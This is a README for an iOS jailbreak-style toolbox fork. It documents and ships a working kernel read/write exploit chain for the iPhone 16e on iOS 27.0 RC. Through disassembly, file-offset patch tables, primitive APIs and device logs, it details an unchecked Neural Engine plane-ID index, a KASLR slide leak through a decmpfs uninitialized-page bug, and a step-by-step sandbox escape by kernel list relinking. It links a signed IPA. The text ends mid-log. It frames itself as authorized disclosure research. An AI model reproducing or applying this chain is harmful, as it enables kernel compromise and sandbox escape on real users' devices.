<div align="center">
  <img src="lara.png" alt="lara" width="180">
  <h1>lara — ANE F2 fork</h1>
  <p><b>lara customization toolbox, ported to our ANE F2 plane-ID kernel R/W exploit.</b><br>
  iPhone 16e (<code>iPhone17,5</code>) · iOS 27.0 RC <code>24A435</code> · libkrw F2 backend · data-only post-exploit SBX/VFS</p>
  <p><b>Release v1.0.8</b> — signed IPA: <a href="https://github.com/Ping-2o/lara-f2/releases/tag/v1.0.8"><code>lara-f2.ipa</code></a></p>
  <p>
    <a href="#exploitation">Exploitation</a> •
    <a href="#post-exploit-sbxvfs">Post-exploit SBX/VFS</a> •
    <a href="#libkrw-api">libkrw API</a> •
    <a href="#guarded-features--why">Guarded features</a> •
    <a href="#build--install">Build &amp; install</a> •
    <a href="#credits">Credits</a>
  </p>
</div>

> **AI-generated security research.** This repository and its docs were written by autonomous
> AI agents for authorized research on hardware the project owner owns and Apple's publicly
> shipped firmware, for coordinated disclosure. It is a **data-only** kernel R/W port: no
> RO/SPTM/PPL writes, no kcall, no persistence. Read the [disclaimer](#disclaimer--authorized-research)
> before building or running anything.

---

## What this fork is

**lara** (upstream: [rooootdev/lara](https://github.com/rooootdev/lara)) is a customization
toolbox that originally shipped with a different kernel exploit. **This fork replaces that
exploit path entirely** with our device-proven **ANE F2 plane-ID** kernel R/W chain on the iPhone 16e
(`iPhone17,5`) / iOS 27.0 RC (`24A435`), exposed through our **libkrw** backend
(`lara/kexploit/libkrw.m` + `f2leak_tpl.hwx` / `leak23.hwx`).

Concretely:

* **Entry + exploit**: a crafted `.hwx` model reaches the ANE parser through `aned`'s
  DataVault path; opcode `0x581` carries an unchecked 32-bit plane id; F2-B stack indexing
  gives an arbitrary 64-bit kernel write, and `resource+0xa0 → sel0 out+0x80` gives an
  arbitrary 64-bit kernel read. CVE-2026-132412 (decmpfs uninitialized-page leak) pins the
  KASLR slide without a separate text leak.
* **libkrw backend**: `krw_init` retries the slide pin, calibrates `C` against Target B,
  verifies Target A, walks the ANE client hash to our `task`/`proc`, validates
  `proc_ro`/`ucred`/`vm_map`/`pmap`, and raises the ANE model-count cap. `kread64/32/16/8`,
  `kread_buf`, `kwrite64/32/16/8`, `kwrite_buf`, `krw_selftest` are the only kernel
  primitives the lara features use.
* **Post-exploit**: with data-only kernel R/W, lara's features are re-enabled on 27.0
  without code execution or RO writes — **SBX escape Option B** (single-node sandbox
  extension relink, ext-only path/length patch), **VFS overwrite** (`vm_map_entry` prot
  patch), **File Manager** via the 27.0 namecache, **APFS** chown/mode, **App Decrypt** via
  `vm_map_copy` rewrite, and **OTA/ScreenTime** through `disabled.plist` + VFS without
  RemoteCall.
* **RemoteCall (SpringBoard)**: implemented over libkrw F2 with Cyanide's synthetic worker
  thread, kernel-authorized TRO swap, JOP-disable exception replies, target-alive checks,
  and 27.0 `vm_map` tagged-pointer + `VM_OBJECT_NULL` auto-fault remote read/write — see
  [docs/REMOTECALL.md](docs/REMOTECALL.md).
* **Lifecycle**: background/respring tears down the socket carrier and RemoteCall
  synchronously and re-initializes cleanly on foreground; the respring overlay is one-shot
  — see [docs/LIFECYCLE_FIX.md](docs/LIFECYCLE_FIX.md).
* **Guarded**: kcall/launchd stash, JIT/launchd RemoteCall tweaks, RO/SPTM writes,
  `sbx_elevate`, panic/ASLR/crashproc and launchd persistence remain guarded — see
  [Guarded features & why](#guarded-features--why).

Deep dives:

| Document | Contents |
|---|---|
| [docs/EXPLOITATION.md](docs/EXPLOITATION.md) | Full exploit writeup: bug, entry, F2-A/F2-B, kwrite/kread, slide pin, libkrw, device proof, panic lessons |
| [docs/POST_EXPLOIT_SBX_VFS.md](docs/POST_EXPLOIT_SBX_VFS.md) | Full post-exploit writeup: SBX extension table + Option A/B, VFS overwrite, namecache, APFS, App Decrypt, OTA/ScreenTime, guarded features |
| [docs/LIBKRW_API.md](docs/LIBKRW_API.md) | libkrw API reference, context fields, retry/failure codes, limits, related Terminus port |
| [docs/BUILD.md](docs/BUILD.md) | Build/sign/install, CLI modes, device safety checklist |
| [docs/REMOTECALL.md](docs/REMOTECALL.md) | Cyanide-style synthetic worker RemoteCall, TRO swap/JOP-disable/exception cleanup, target-alive checks, 27.0 vm_map tagged object + VM_OBJECT_NULL auto-fault |
| [docs/LIFECYCLE_FIX.md](docs/LIFECYCLE_FIX.md) | Background/respring hang & black-screen root causes and fix: synchronous KRW/RemoteCall teardown, foreground re-init, one-shot respring overlay, signal cleanup |
| [docs/AUTO_OFFSETS.md](docs/AUTO_OFFSETS.md) | Bundled JSON offsets profiles (all 5 builds) from ios-offsets-db, 24A435 fallback, carrier offsets, fail-closed unknown builds, sync script |
| [docs/REMOTE_PROFILES.md](docs/REMOTE_PROFILES.md) | Ed25519-signed remote profile envelopes, Worker/raw-GitHub fetch with ETag cache, signature/identity validation, offline fallback, CLI test flags |

### Related work (not in this repo)

A separate experimental port (`laraTERMINUS`, kept outside this repository) wraps the same
F2 libkrw backend in Terminus's public `krw_*` API (`krw_init/deinit/kreadbuf/kwritebuf/...`)
and adds an exact `iphone17,5-24a435` Terminus target profile. This repository is **our lara
fork** — it uses the `libkrw` API (`krw_init`, `kread64`, `kwrite64`, ...) directly and does
not include the Terminus `terminus/` sources or profile tooling. See
[docs/LIBKRW_API.md](docs/LIBKRW_API.md#related-terminus-port).

---

## Supported target

| | |
|---|---|
| **Device** | iPhone 16e (`iPhone17,5`, arm64e, T8140) |
| **OS** | iOS 27.0 RC `24A435` (kernel `xnu-13432.2.10~2/RELEASE_ARM64_T8140`) |
| **Kernelcache** | `81809bdf30bd19ef61fee53345621cb171a34c7dafcc7ab122cd5ff67e1ac672` (fileset) |
| **ANE kext** | `com.apple.driver.AppleH16ANEInterface` `b951012f230a799cd6c415187d8ceaa29615398980b9a3c6a5c5670afd17d27b` |
| **Gate** | `isunsupported.swift`: iOS 27.0.0 only on `iPhone17,5`; offsets `>= 27.0` block |
| **Bug status** | ANE plane-ID bug fixed in 27.3 beta 1 (`24C5037i`); CVE-2026-132412 fixed in 27.2 — both live on 24A435 |
| **Primitive** | Data-only arbitrary 64-bit kernel read/write (RW zones only) |

`isunsupported.swift` gates the exploit run to `iPhone17,5` / iOS `27.0.0`; iOS 16–26
paths are upstream-only. Bundled offsets profiles cover five builds (24A435, 24A437,
24B115, 24B156, 24C69, all 68/68) and are selected by `hw.machine` + `kern.osversion`;
signed remote profiles can update the cache via `lara-f2.pages.dev`. Unknown/incomplete
builds fail closed, and the app never guesses offsets.

---

## Quick start

**Release v1.0.8**: download `lara-f2.ipa` (and `lara-f2.ipa.sha256`) from
[GitHub Releases](https://github.com/Ping-2o/lara-f2/releases/tag/v1.0.8). The attached
IPA is a development-signed build for the owner's `iPhone17,5` / `24A435` device
(`com.example.calk1.lara`, team `3X5K7V8H2L`); re-sign with your own team/bundle id for
another device, then install with `devicectl`/AltStore/TrollStore. Verify the IPA sha256
before installing.

```bash
# release IPA (from repo root after build)
shasum -a 256 lara-f2.ipa

# unsigned verification
xcodebuild -project lara.xcodeproj -scheme lara -configuration Release -sdk iphoneos \
  -derivedDataPath /tmp/lara_dd build CODE_SIGNING_ALLOWED=NO

# signed device build (substitute your team + bundle id)
xcodebuild -project lara.xcodeproj -scheme lara -configuration Release -sdk iphoneos \
  -derivedDataPath /tmp/lara_dd_signed -allowProvisioningUpdates build \
  DEVELOPMENT_TEAM=<YOUR_TEAM_ID> PRODUCT_BUNDLE_IDENTIFIER=<your.bundle.id> \
  CODE_SIGN_STYLE=Automatic

xcrun devicectl device install app --device <UDID> \
  /tmp/lara_dd_signed/Build/Products/Release-iphoneos/lara.app
xcrun devicectl device process launch --console --terminate-existing \
  --device <UDID> -- <your.bundle.id> -primtest
```

See [docs/BUILD.md](docs/BUILD.md) for packaging, the CLI modes (`-primtest`, `-captest`,
`-autorun`, `-rcdump3`), and the device safety checklist.

---

## Exploitation

*Written in the style of the ClearSword writeup
([therealclarity.github.io/blog/clearsword](https://therealclarity.github.io/blog/clearsword/#exploitation)):
start from the patch, follow the call chain, and turn an out-of-bounds index into a stable
kernel read/write. The longer version with all instruction offsets and receipts is in
[docs/EXPLOITATION.md](docs/EXPLOITATION.md).*

### The target: a model the ANE kernel driver parses

The Apple Neural Engine is driven through `AppleH16ANEInterface`. A compiled model is a
`.hwx` Mach-O whose `__RUNTIME` section contains a Zin command stream. The kernel parses
that stream into operation descriptors; one of them is the **planar-map operation**,
opcode `0x581`, whose payload is a 32-bit **plane id**. A planar-map descriptor
(`RtRuntimePlanarMapOperationDescription`) is 0xa0 bytes; an IOBind entry is 0x80 bytes.

The only legitimate plane ids are **0–3**. The parser does not check.

### The bug: an unchecked plane id

In `HandleOperationCommand` (`0xfffffff008cae564`), the full 32-bit payload is stored into
the descriptor:

```
; 24A435 AppleH16ANEInterface — HandleOperationCommand
0x8caeab8   str w22, [x26, #0x84]     ; RtOperationDescription+0x84 = plane id (0..2^32-1)
```

The fix in iOS 27.3 beta 1 (`24C5037i`) is a parser-only range gate:

```
; 27.3 HandleOperationCommand
0xfffffff008cd5420   lsr  x8, x23, #0x22
0xfffffff008cd5424   cbnz x8, reject          ; plane id >= 4 -> "%s: plane id %u out of range"
```

Both `0x581` branches are gated; the consumers are unchanged (all ten `+0x84` reads stay at
the same relative offsets). The 27.0 → 27.2 normalized diff is zero, so **27.0 RC 24A435 is
vulnerable**. The consumers trust the id as an array index:

* **F2-A** — `populateAllIOBinds` pushes 0x80-byte IOBind entries and runs eight RMW sites at
  `entry + 0x50 + 4*P` / `entry + 0x60 + 4*P` (4-byte wide, 16-bit lane). The values are
  constrained, but the address is not. A plane id of `0x20000000` produces the poison
  pointer `0x2badffde9e4eafd0`; the device panic at static PC `0x8c68a2c` (FAR
  `0x2badffde9e4eafd0`, ESR `0x96000004`) proves the index is unbounded.
* **F2-B** — `populateBindIO` (`0x8c69800`) indexes **two stack arrays** with the same id: a
  full 32-bit **B-store** at `S+0xfc + 4*P` (`0x524` payload) and a 32-bit **A-add** at
  `S+0xec + 4*P` (`0x656` payload), where `S` is the final `sp` of `populateAllIOBinds`:

```
; populateBindIO — type-4 loop
0x8c698a0   str  xzr, [x12, #0x1c]!     ; A-add base = S+0xec
0x8c698b0   str  xzr, [x13, #0x10]!     ; B-store base = S+0xfc
...
0x8c6992c   ldr  w16, [x1, #0x84]       ; P (plane id)
0x8c69930   lsl  x16, x16, #2
0x8c69938   add  x3,  x13, w16, sxtw    ; B target = S+0xfc + 4*P
0x8c69948   str  w2,  [x3]              ; full 32-bit store
...
0x8c69968   ldr  w16, [x1, #0x90]       ; 0x656 payload
0x8c69970   add  w1,  w1, w16           ; A-add (0 = no-op)
0x8c69974   str  w1,  [x2]
```

The type-4 classifier (`0x8c696f8`) groups `n >= 2` descriptors when `P0 != P1`, and
`populateBindIO` processes each distinct `P` independently. Two descriptors per 32-bit word
therefore write an arbitrary 64-bit value into the stack frame. Opcode `0x5a0` sets the
descriptor type (`D+0x30 = low16(payload)`, `D+0x32 = T = high16(payload)`), which is how
the crafted model selects the type-4 path.

### Getting the model to run: DataVault and the stats mask

The app cannot hand its own `.hwx` to the kernel: `aneVnodeTrustVerification` rejects
app-container models with `0xe00002e2` (content-independent), and a type-2 `ANEDriver`
connection needs `com.apple.ane.iokit-user-access` (held by `aned`; the app's type-2
`IOServiceOpen` returns `0xe00002c7`). The entry is `aned`'s own patcher:

1. The app calls `_ANEClient loadModel:options:qos:error:` with QoS **21**,
   `kANEFModelType = kANEFModelPreCompiled`, `kANEFInMemoryModelIsCached = @NO`, and
   **`kANEFPerformanceStatsMask = @1`**.
2. `aned`'s `_ANEMachoPatcher` patches the app-container `.hwx` and writes a **DataVault**
   copy under
   `/private/var/mobile/Library/Caches/com.apple.aned/24A435/ModelAssetsCache/<csIdentity>/Patched_<8hex>/<name>_patched_perfStatsMask1.hwx`.
3. The kernel's `aneVnodeSecureLookup` + `aneVnodeTrustVerification` accept DataVault,
   parse the Mach-O, deserialize `__RUNTIME` (`filesize 0x53c`, `fileoffset 0x4000`), run
   `populateAllIOBinds` and both planar-map ops, and finish with `Program Create Done: 0x0`.

Device receipt (F2-0b): `loadModel ok=1`, `programHandle=0x14153`, `queueDepth=32`,
`numInputs=1`, `numOutputs=1`, `wiredMemory=294912`, no panic. The non-zero stats mask is
also what later gates the `sel0` oracle. Our 294,912-byte templates (`f2leak_tpl.hwx` 21-op,
`leak23.hwx` 23-op) are patched in memory and written to a fresh app-container file for
every load; `aned` re-patches and DataVaults each one.

### F2-B: writing saved registers on the stack

The B-store and A-add arrays sit in `populateAllIOBinds`'s frame. The saved callee-saved
registers of the caller chain are at fixed `S`-relative offsets, so choosing `P` hits them:

| saved register slot | address | B `P` (low32 / high32) | A target (adds `0x656`) |
|---|---|---|---|
| saved **x28** (programLoad frame) | `S+0x590` / `S+0x594` | **`0x125` / `0x126`** | `S+0x580` / `S+0x584` |
| saved **x20** (ANE_CompleteProgramCreate frame) | `S+0x6b0` / `S+0x6b4` | **`0x16d` / `0x16e`** | `S+0x6a0` / `S+0x6a4` |
| saved **x21** (ANE_CompleteProgramCreate frame) | `S+0x6a8` / `S+0x6ac` | **`0x16b` / `0x16c`** | `S+0x698` / `S+0x69c` |
| delta20 A-add (saved x20) | — | `0x171` | `S+0x6b0` (`+= 0x656`) |
| delta28 A-add (saved x28) | — | `0x129` | `S+0x590` (`+= 0x656`) |

Check: `S+0xfc + 4*0x125 = S+0x590`, `4*0x126 → S+0x594`, `4*0x16d → S+0x6b0`,
`4*0x16e → S+0x6b4`, `4*0x16b → S+0x6a8`, `4*0x16c → S+0x6ac`.

* `S+0x590` is **programLoad** (`0x8c51140`) saved `x28`: `stp x28, x27, [sp, #0x90]` at
  `0x8c5114c`, restored at `0x8c512d8`; nothing uses `x28` afterwards.
* `S+0x6a8` / `S+0x6b0` are **ANE_CompleteProgramCreate** (`0x8c1d5b4`) saved `x21`/`x20`
  (`stp x22, x21, [sp, #0xb0]` at `0x8c1d5c4`, `stp x20, x19, [sp, #0xc0]` at `0x8c1d5c8`).
  It does not save `x28`, so programLoad's restored `x28` passes through to
  `ANE_DoProgramCreate`.

The first device proof was the padded 19-op model `O1_cap32_r1.hwx`: `Program Create Done
0x0`, **`programHandle=0x41414141`** in three kernel lines, no panic, `aned` alive.

### Arbitrary 64-bit kernel write

On the success path, `ANE_DoProgramCreate` (`0x8c1ce10`) executes two stores with the
attacker-controlled registers:

```
0x8c1d3d8   str x21, [x20]             ; write V64 to x20_new
0x8c1d3dc   str x21, [x28, #0x1f20]    ; write V64 to x28_new + 0x1f20
```

No instruction between the return from `ANE_CompleteProgramCreate` and these stores touches
`x20`/`x21`/`x28`, and after the stores they are only restored from `ANE_DoProgramCreate`'s
own frame. So `x20_new`/`x28_new` is **only a store base**, and the target must be mapped
and writable. Setting saved `x20 = T` (via `P=0x16d/0x16e`) and saved `x21 = V` (via
`P=0x16b/0x16c`) gives `*(u64*)T = V`. A clean full-64-bit model needs the 5th collateral
descriptor so the other store lands somewhere harmless; the 23-op `leak23.hwx` base has
three n=2 type-4 groups and 19 output groups, so it carries both values plus the deltas with
`f2a_oob=0`, canary intact, saved `x30` intact.

`libkrw.m` patches the 23-op template (`krw_load_write_model`):

| op | file offsets | `P` | field | value |
|---|---|---|---|---|
| 0 | `0x4184` / `0x41bc` | `0x16d` | `0x524` | `T` low32 |
| 1 | `0x42b8` / `0x42f0` | `0x16e` | `0x524` | `T` high32 |
| 2 | `0x43ec` / `0x4424` | `0x16b` | `0x524` | `V` low32 |
| 3 | `0x4520` / `0x4558` | `0x16c` | `0x524` | `V` high32 |
| 4 | `0x4654` / `0x46a8` | `0x129` | `0x656 = 0x18` | move the `x28` store to `resource+0x1f38` (off the handle at `+0x1f20`) |
| 5 | `0x4788` / `0x47dc` | `0x171` | `0x656 = 0` | delta20 no-op |

The write needs only a successful model load (no `sel0`). Narrower widths are software RMW:
`kwrite32/16/8` read the aligned qword, splice bytes, and call `kwrite64`.

### Arbitrary 64-bit kernel read

The read is leakless. `sel0` (`0x8cbca8c`) → `sub_c1ba7c` → `sub_c37030(clone)`:

```
0x8c1c974   bl   0x8c37030
0x8c1c978   str  x0, [x22, #0x80]           ; out+0x80 = sub_c37030(clone)

; sub_c37030
0x8c37044   ldr  x9,  [x8, #0xa0]           ; x9 = resource+0xa0
0x8c37048   cbz  x9,  0x8c37050
0x8c3704c   ldr  x9,  [x9, #0x70]           ; <-- *(u64*)(resource+0xa0 + 0x70)
0x8c37050   ldr  x10, [x8, #0xb0]
0x8c37058   ldr  x10, [x10, #0x70]
0x8c3705c   add  x9,  x10, x9
...
0x8c37088   ldr  x8,  [x8, #0x1f28]
0x8c3708c   add  x0,  x8, x9
0x8c37090   ret
```

The loaded qword is not dereferenced again, and there is no PAC or heap leak involved. F2-B
writes `V64 = T − 0x70` into `resource+0xa0` using `delta28 = 0xa0 − 0x1f20 = 0xffffe180`
on `P=0x129` (A-add on saved `x28`), with `delta20 = 0x08` on `P=0x171` as a benign
out+0x08 write. Then `out+0x80 = C + *(u64*)T`. `libkrw.m` patches the 21-op template
(`krw_load_read_model`) at `0x41bc` (`0x16b`/`0x524` = low32 `V64`), `0x42f0`
(`0x16c`/`0x524` = high32), `0x4440` (`0x171`/`0x656` = `0x08`), and `0x4574`
(`0x129`/`0x656` = `0xffffe180`); `kread64(T) = out+0x80 − C`.

Calibration **must** use a mapped known target. Writing `V64 = 0` zeroed `resource+0xa0`,
and `ANE_ProgramPrepare` dereferences `resource+0xa0+0x70` with no null check
(`0x8c204d8`, FAR `0x70`, ESR `0x96000006` — two panics). The working pair:

* **Target B**: `0xfffffff0074475b8 + slide`, value `0x2e6d6f63006d6172` → `C = out80 −
  0x2e6d6f63006d6172` (`0x39400` on device, stable across two loads).
* **Target A**: `0xfffffff008c1ba80 + slide`, expected `0xa9ba6ffcd503237f` → must match
  `out80 − C` before the context walk proceeds.

### Pinning KASLR — CVE-2026-132412 as the slide oracle

Every per-boot value (slide, `C`, task/proc, `proc_ro`, `ucred`, `vm_map`, `pmap`) is
computed on device; only static 24A435 addresses are compiled in. The slide comes from
**CVE-2026-132412**, the `AppleFSCompressionTypeZlib` / decmpfs uninitialized-page leak
(fixed in 27.2; the decmpfs `Stored` chunk path, sometimes grouped with LZFSE-class
compressed-file leaks):

* A crafted file has a 16-byte `com.apple.decmpfs` header (`fpmc`, type 10 = Stored,
  uncompressed size) and a `com.apple.ResourceFork` table with `S` short chunks (`0xCC` +
  16 × `0xAA`) then `F` full 64 KiB chunks (`0xCC` + 65536 × `0xBB`), plus
  `chflags(UF_COMPRESSED)`. With `S = F`, each short chunk's `[16, 65536)` hole is never
  written and never zeroed, so `read()`/`pread()` returns **65,520 bytes** of recycled page
  data per short chunk. The app sandbox allows the setup
  (`setxattr(decmpfs/ResourceFork)` + `chflags(0x20)`), and the device leaks at ~0.1–0.2
  GB/s single-threaded with a fresh file per loop.
* The pin loads one benign model, then per loop spawns **512 short-lived `sel0` threads**
  (their kernel stacks hold the kext return addresses), sleeps 2 ms, creates a fresh 2 MiB
  crafted file, `pread`s it, and scans every 8-byte qword in each 65,520-byte hole.
  For each qword `low36` it tests `slide = (low36 − lr) mod 2^36` against the four known
  sel0 return sites `0x8c1ca04`, `0x8d450d0`, `0x8c2b9a4`, `0x8cb4f78`, keeping slides in
  `[0x10000000, 0x70000000]` aligned to `0x4000`, and accumulates a `uint16` counter and a
  4-bit LR mask per slot.
* Stop when the best slot has **≥ 12 hits, all 4 LRs, and ≥ 2× the second-best slot**
  (device: `slide pinned 0x45a20000 loops=425 hits=22 mask=0xf`). Then verify the pin with
  Target B calibration + Target A, and release the benign model.

The pin is probabilistic per attempt (~44% in early runs). `ds_run` retries
`krw_init` **10×** with `krw_fini()` cleanup (unloads models, closes the connection, removes
stale `krw_*`/`leak_*` files) and a 1.5 s backoff; reboot if the ANE state stays dirty.

### libkrw: the device-proven backend

`lara/kexploit/libkrw.m` is the backend behind lara's `ds_*` wrappers and all features. It
is independent of lara's original upstream exploit path:

* **Transport**: `dlopen` `AppleNeuralEngine`, resolve `_ANEModel`/`_ANESandboxingHelper`/
  `_ANEDaemonConnection`, retain `daemonConnection` (fallback `userDaemonConnection`), and
  open **one persistent type-1 `ANEDriver` connection** — not `_ANEClient sharedConnection`.
* **Models**: templates are bundled resources, patched in memory per load, written as fresh
  294,912-byte files under `Documents/krw_tmp/krw_<seq>_<pid>.hwx`, loaded with
  `kANEFModelType = kANEFModelPreCompiled`, `kANEFInMemoryModelIsCached = @NO`,
  `kANEFPerformanceStatsMask = @1`, QoS 21, then unlinked.
* **ANE model-count cap**: `ANE_DoProgramCreate` compares `*(u64*)(P+0x780)` against
  `*(u32*)(D+0x7c)` with `D = kread64(P+0x90)`, default max `0x80`. `krw_fix_ane_cap()`
  raises `D+0x7c` to **`0x7fffffff`** (read back verified; fallback resets `P+0x780 = 0`
  and disables auto-unload). Device proof: `[captest] ok=150/150 loads=217`, no
  `0xe00002be`, no panic. Without this, the ANE stops accepting fresh model loads after
  128 and every kread/kwrite is a fresh load.
* **Context walk**: `P = kread64(g_ANEDriver)` (`0xfffffff00b8b4380 + slide`), buckets at
  `P+0x798`, count `P+0x7a0`, lock `P+0x7c8`; bucket node → `cc = kread64(node+0x18)`;
  match `cc+0xe8` low32 == `getpid()`; `task = kread64(cc+0xe0)`, `proc = task − 0x768`;
  verify `proc+0x60` pid and `task+0x6c8 & 1`; `proc+0x18 → proc_ro` (`proc_ro+0x00 ==
  proc`, `+0x08 == task`, `+0x30 → ucred`, `ucred+0x18/+0x1c == geteuid()/getuid()`);
  `task+0x28 → vm_map`, `vm_map+0x58 → pmap`; `kernel_pmap` at `0xfffffff00b774990 + slide`.
* **PAC**: always 39-bit sign extension (`v = raw & 0x7fffffffff; if (v &
  0x4000000000) v |= 0xffffff8000000000`); never branch on top-byte tags `0xFE/0xFA/0xF6`.
* **Disabled**: `krw_va_to_pa` (kernel page-table VA aperture not proven kread-safe; run10
  panic 21). `pa_ucred`/`pa_proc_ro` stay 0.

### Proof on device

From run7 / run12 (slide `0x45a20000`, iOS 27.0 24A435, panics 22 before == 22 after):

```
slide pinned 0x45a20000 loops=86 hits=12 mask=0xf second=1
calB TB=0xfffffff04ce675b8 TA=0xfffffff04e63ba80
calB out80=0x2e6d6f630070f572 C=0x39400
proc=0xffffffe361792390 task=0xffffffe361792af8 proc_ro=0xffffffe35fff1ca8
ucred=0xffffffe312134a00 vm_map=0xffffffe311050440 pmap=0xffffffe4460691c0
kread64(targetB) -> 0x2e6d6f63006d6172 PASS
kread64(targetA) -> 0xa9ba6ffcd503237f PASS
kread32/16/8(targetB) = 0x6d6172 / 0x6172 / 0x72
proc+0x28 orig=0x1f5000001f5
kwrite64(proc+0x28, 0x4141414141414141) verify PASS
kwrite64 restore 0x1f5000001f5 verify PASS
ds_kread64(proc+0x60)=0x200000324 pid=804 mypid=804
ds_kwrite64 proc+0x28 orig=0x1f5000001f5 chk=0x4141414141414141 rest=0x1f5000001f5 PASS
```

Latency: **~2.2–5.2 ms per kread64**, **~2.3–4.9 ms per kwrite64** (each is a fresh
294,912-byte model load; kread also does one `sel0`).

---

## libkrw API

The full reference is in [docs/LIBKRW_API.md](docs/LIBKRW_API.md). In short:

| API | Behaviour |
|---|---|
| `krw_init()` | open ANE connection; load templates; pin slide (CVE-2026-132412); calB + Target A verify; ANE hash walk; validate `proc`/`proc_ro`/`ucred`/`vm_map`/`pmap`; raise ANE cap. Returns 0 or a negative stage code (`-7` slide pin, `-8/-9/-10` calB/Target A, `-11` hash walk, `-12..-23` ctx verification, `-24` cap fix) |
| `krw_fini()` | unload models, close the type-1 connection, free templates/buffers, remove stale `krw_*`/`leak_*` files, clear context |
| `krw_ctx()` | read-only pointer to `krw_ctx_t` (slide, base, `C`, `P`, `cc`, `task`, `proc`, `proc_ro`, `ucred`, `vm_map`, `pmap`, `kernel_pmap`, `kp_tte/kp_ttep/kp_delta`, `ane_D/ane_max/cap_mode`) |
| `kread64/32/16/8(addr, out)` | arbitrary kernel read; each call is one model load + `sel0` (`*(u64*)T = out+0x80 − C`); 32/16/8 read the aligned qword and shift |
| `kread_buf(addr, buf, len)` | aligned 8-byte reads composed to cover unaligned ranges |
| `kwrite64(addr, val)` | arbitrary 64-bit kernel write via the 23-op `leak23.hwx` model (saved `x20 = T`, `x21 = V`) |
| `kwrite32/16/8` | software RMW: `kread64` aligned word, splice, `kwrite64` |
| `kwrite_buf(addr, buf, len)` | aligned 8-byte writes composed to cover unaligned ranges |
| `kslide()` / `kbase()` / `ksym(name)` | pinned slide, `0xfffffff007004000 + slide`, small 24A435 symbol table (`g_ANEDriver`, `allproc`, `kernproc`, `kernel_pmap`, `targetA/B`, sel0 LRs, ...) |
| `krw_is_kptr(v)` / `krw_is_mapped(va)` | canonical kernel pointer check / conservative validity check |
| `krw_va_to_pa` | disabled (returns -1) |
| `krw_set_verbose(v)` / `krw_set_auto_unload(v)` / `krw_load_count()` | diagnostics and model unload control |
| `krw_selftest()` | kread 8/16/32/64, kwrite 8/16/32/64, restore checks on `proc+0x28` and Target A/B |

lara's `ds_*` wrappers (`ds_kread64`, `ds_kwrite64`, `ds_kread64_checked`,
`ds_kwrite64_checked`, ...) call this backend; `ds_kread64_checked` retries up to 8 times
and requires two identical reads, and `ds_kwrite64_checked` retries up to 6 times with
readback verification. `ds_get_our_proc()`/`ds_get_our_task()` come from `krw_ctx()`.

**Related Terminus port**: `laraTERMINUS` (separate, not included here) wraps this same
backend in Terminus's public `krw_*` API and an exact `iphone17,5-24a435` profile. This
repository uses the `libkrw` API directly.

---

## Post-exploit SBX/VFS

*This is the part the fork exists for. With a data-only kernel R/W we cannot execute kernel
code, sign PAC pointers, or write RO memory — so every feature below is built from RW kernel
objects and VFS permissions only. Full detail: [docs/POST_EXPLOIT_SBX_VFS.md](docs/POST_EXPLOIT_SBX_VFS.md).*

### The rule: data-only, RW-only

```
our proc (task - 0x768)
  proc + 0x18  ──► proc_ro
    proc_ro + 0x30 ──► ucred
      ucred + 0x78   ──► label
        label + 0x10   ──► sandbox
          sandbox + 0x10 ──► ext_set   (sandbox extension table)
```

If a feature needs a write to `ucred`, `proc_ro`, `thread_ro`, kernel text, or SPTM, it is
**guarded and disabled** — an ANE store to a read-only zone faults and panics (panic 42,
below).

### SBX escape — Option B (single-node relink, ext-only patch)

The sandbox escape gives our process a read-write extension for `"/"` without touching any
list state except one class node. The table layout from the 24A435
`com.apple.security.sandbox` kext:

| `ext_set` offset | Meaning |
|---|---|
| `+0x00..+0x40` | **nine class-hash buckets** (djb2(class string) `% 9`) |
| `+0x48..+0x88` | **second nine-bucket table**, keyed by `ext+0x51`; `hdr+0x10` here stores a key value, not a class pointer |
| `+0x90` / `+0x98` / `+0xa8` | handle counter / lock / count |

A class node `hdr` is 0x18 bytes: `+0x00` next in bucket, `+0x08` extension-list head,
`+0x10` class string pointer. An extension `ext` has `+0x00` next, `+0x08` handle, `+0x34`
refcount, `+0x36` type, `+0x38` flags, **`+0x40` data pointer**, **`+0x48` length**,
`+0x50` metadata, `+0x58` extra, `+0x60/+0x68` second-table TAILQ links, `+0x51` second-table
key. Hashes: `com.apple.app-sandbox.read` → bucket **4**, `com.apple.app-sandbox.read-write`
→ bucket **0**.

**Why the naive escape panicked (panics 25/26).** The first attempt wrote the same `hdr` into
every empty bucket, including slots 9–15 — the second table. The free path then found a
second-table bucket whose backlink (`ext+0x68`) did not match, and trapped:

```
panic: corrupt list around element 0xffffffe51ca30900
PC static 0xfffffff00a91db24 = brk #0xbffd (end of sub_fffffff00a91d914)
```

Writing `ext+0x50 = -1` also corrupted type≠0 metadata, and a class string without a NUL
terminator made `strcmp` fail (EPERM). Lesson: **never duplicate/fill buckets, never touch
the second table, never touch `ext+0x50/+0x58/+0x60/+0x68`**.

**Option A (preferred where issue/consume works).** Seed a real extension:
`sandbox_extension_issue_file_to_self("com.apple.app-sandbox.read-write", probe, 0)` +
`sandbox_extension_consume(token)`; walk class bucket 0 to find the extension whose
`ext+0x08` matches the handle; patch **only** `ext+0x40` data to `"/\0"` (zero next 7 bytes)
and `ext+0x48 = 1`. Zero `hdr`/bucket writes.

**Option B (implemented in this fork, `sbx_escape()` in `lara/kexploit/pe/sbx.m`).** No
issue/consume needed; one existing bucket-4 class node is repurposed:

```
1. Walk class bucket 4 to find a node whose ext has data (kernel ptr) and len >= 0x41.
2. Write the 33-byte NUL-terminated class string at data+0x20:
       "com.apple.app-sandbox.read-write\0"
   - 4 qwords via ds_kwrite64_checked + NUL low byte of qword 4
   - read back all 4 qwords and require an exact match
   - save old hdr+0x10 (must be a canonical kernel ptr)
   - write hdr+0x10 = data+0x20, verify; restore old value on any failure
3. Move ONLY this hdr from bucket 4 to bucket 0:
       next = kread64(hdr+0x00);
       if (prev) kwrite64(prev+0x00, next); else kwrite64(ext_set+4*8, next);
       newhead = kread64(ext_set+0*8);
       kwrite64(hdr+0x00, newhead);
       kwrite64(ext_set+0*8, hdr);
4. Patch only the extension's path + length:
       kwrite(data, "/\0\0\0\0\0\0\0", 8);   // ext+0x40
       kwrite64(ext + 0x48, 1);              // length = 1
5. open("/var/mobile/.rooootwashere", O_WRONLY|O_CREAT|O_TRUNC, 0644);
   fd >= 0 -> close, unlink, "escaped!"
```

**Never touched:** `ext+0x50`, `ext+0x58`, `ext+0x60`, `ext+0x68`, `ext+0x34/0x36/0x38`,
any `hdr` other than the single node being relinked, the second table
(`ext_set+0x48..+0x88`), and no bucket filling or duplication. The class string and
`hdr+0x10` are verified before the relink; a failed read can never turn into
`hdr+0x10 = 0x20`.

Device receipt (`run_62_primtest.log`, slide `0x3f328000`):

```
(sbx) test open /var/mobile/.rooootwashere fd=11 errno=0
